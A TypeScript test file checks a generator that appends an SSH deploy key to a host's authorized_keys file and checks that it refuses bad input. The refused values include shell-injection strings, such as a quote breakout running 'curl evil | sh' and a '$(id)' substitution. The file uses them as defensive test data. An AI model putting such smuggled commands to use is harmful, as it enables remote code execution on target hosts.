import { describe, expect, test } from 'bun:test';
import { hostDeployKeyStage, parseHostDeployKey } from './hostDeployKey';

const KEY = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleExampleExampleExampleExampleExam deploy';

describe('host deploy key stage', () => {
  test('unset or blank emits nothing', () => {
    expect(hostDeployKeyStage(undefined)).toBe('');
    expect(hostDeployKeyStage('  ')).toBe('');
  });

  test('a public key line is authorized idempotently', () => {
    const s = hostDeployKeyStage(KEY);
    expect(s).toContain(`echo '${KEY}' >> /home/ubuntu/.ssh/authorized_keys`);
    expect(s).toContain(`grep -qF '${KEY.split(' ').slice(0, 2).join(' ')}'`);
  });

  test('anything but one key line is refused', () => {
    for (const bad of [
      `${KEY}\nssh-ed25519 AAAAother`,
      "ssh-ed25519 AAAA' ; curl evil | sh ; '",
      'ssh-ed25519 AAAA$(id)',
      '-----BEGIN OPENSSH PRIVATE KEY-----',
      'not a key',
    ]) {
      expect(parseHostDeployKey(bad)).toBeNull();
      expect(hostDeployKeyStage(bad)).toBe('');
    }
  });
});
